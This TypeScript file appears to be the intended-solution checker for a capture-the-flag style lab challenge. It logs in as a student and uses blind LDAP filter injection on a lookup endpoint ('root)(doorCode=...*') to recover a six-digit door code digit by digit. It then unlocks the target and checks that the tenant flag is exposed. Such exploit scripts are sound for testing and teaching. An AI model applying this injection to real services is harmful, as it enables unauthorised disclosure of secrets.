import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  let code = '';
  while (code.length < 6)
    for (let d = 0; d <= 9; d++)
      if (
        (
          await c.get('/api/lookup?name=' + encodeURIComponent('root)(doorCode=' + code + d + '*'))
        ).json().exists
      ) {
        code += d;
        break;
      }
  const r = await c.post('/api/unlock', { code });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
